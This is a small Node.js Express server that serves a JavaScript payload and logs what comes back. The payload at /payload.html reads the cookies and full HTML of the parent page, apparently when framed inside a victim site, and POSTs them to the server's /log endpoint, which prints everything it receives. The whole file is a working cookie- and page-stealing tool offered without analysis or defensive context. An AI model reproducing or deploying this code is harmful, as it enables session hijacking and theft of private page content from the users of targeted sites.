const express = require('express');
const app = express();

app.use(express.text({ type: "*/*" }));

// Serve payload
app.get('/payload.html', (req, res) => {
  res.send(`
  <script>
  (async () => {
    try {
      let data = {
        cookie: parent.parent.document.cookie,
        html: parent.parent.document.documentElement.outerHTML
      };

      await fetch("/log", {
        method: "POST",
        body: JSON.stringify(data)
      });

    } catch (e) {
      fetch("/log?err=" + encodeURIComponent(e));
    }
  })();
  </script>
  `);
});

// Log endpoint
app.post('/log', (req, res) => {
  console.log("DATA:", req.body);
  res.send("ok");
});

app.get('/log', (req, res) => {
  console.log("QUERY:", req.query);
  res.send("ok");
});

app.listen(3000, () => console.log("Server running"));
